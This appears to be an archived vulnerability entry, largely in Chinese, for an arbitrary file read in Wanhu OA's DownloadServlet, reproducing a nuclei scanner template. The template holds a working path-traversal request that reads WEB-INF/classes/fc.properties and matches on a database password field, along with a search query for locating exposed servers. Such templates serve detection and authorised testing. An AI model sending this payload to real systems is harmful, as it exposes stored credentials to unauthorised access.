---
title: 'wanhuoa-downloadservlet-lfi: Wanhu OA DownloadServlet - Remote File Disclosure'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: Wanhu OA DownloadServlet
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wanhu/wanhuoa-downloadservlet-lfi.yaml
biupoc_url: https://poc.biu.life/ti/yRx3Cm03Rr9rPEmhx3U0qU-73bubgdWu3txTrdBz7PpQbo4pu7mHB3QzlK4Et-3dnbcNc3SIYtUlCqYQTTZaOJXgRc84cc0FGQcATUaZx1y1M1OwD8nB0NgT
references:
- https://s4e.io/tools/wanhu-oa-arbitrary-file-read-scanner
- https://mygit.osfipin.com/release/79867534
- https://s4e.io/tools/wanhu-oa-arbitrary-file-upload
---

# wanhuoa-downloadservlet-lfi: Wanhu OA DownloadServlet - Remote File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yRx3Cm03Rr9rPEmhx3U0qU-73bubgdWu3txTrdBz7PpQbo4pu7mHB3QzlK4Et-3dnbcNc3SIYtUlCqYQTTZaOJXgRc84cc0FGQcATUaZx1y1M1OwD8nB0NgT) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Wanhu OA DownloadServlet
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file reading vulnerability in the Wanhu OA DownloadServlet interface. An attacker can use the vulnerability to read sensitive files in the server and obtain sensitive information.

## PoC

```yaml
id: wanhuoa-downloadservlet-lfi

info:
  name: Wanhu OA DownloadServlet - Remote File Disclosure
  author: wpsec
  severity: high
  description: |
    There is an arbitrary file reading vulnerability in the Wanhu OA DownloadServlet interface. An attacker can use the vulnerability to read sensitive files in the server and obtain sensitive information.
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20DownloadServlet%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20DownloadServlet%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-23,CWE-73
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="万户网络-ezOFFICE"
  tags: oa,wanhu,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/defaultroot/DownloadServlet?modeType=0&key=x&path=..&FileName=WEB-INF/classes/fc.properties&name=x&encrypt=x&cd=&downloadAll=2"

    matchers:
      - type: dsl
        dsl:
          - "status_code == 200"
          - "contains(body,'ccerp.password')"
          - "contains(header,'application/x-msdownload')"
        condition: and
# digest: 4a0a004730450220478ebfa639ad618948fe7ba1f681fcc3317da9d341648a1a050c41ea2a8501180221009d3514c5e10b37b834d7981d23cf49e9dc7ccafdb556fa7cfb67a375f48f52e5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wanhuoa-downloadservlet-lfi-wanhu-oa-downloadservlet-remote-file-disclosure.yaml`](../../pocs/2025/2025_wanhuoa-downloadservlet-lfi-wanhu-oa-downloadservlet-remote-file-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wanhu/wanhuoa-downloadservlet-lfi.yaml
- https://s4e.io/tools/wanhu-oa-arbitrary-file-read-scanner
- https://mygit.osfipin.com/release/79867534
- https://s4e.io/tools/wanhu-oa-arbitrary-file-upload
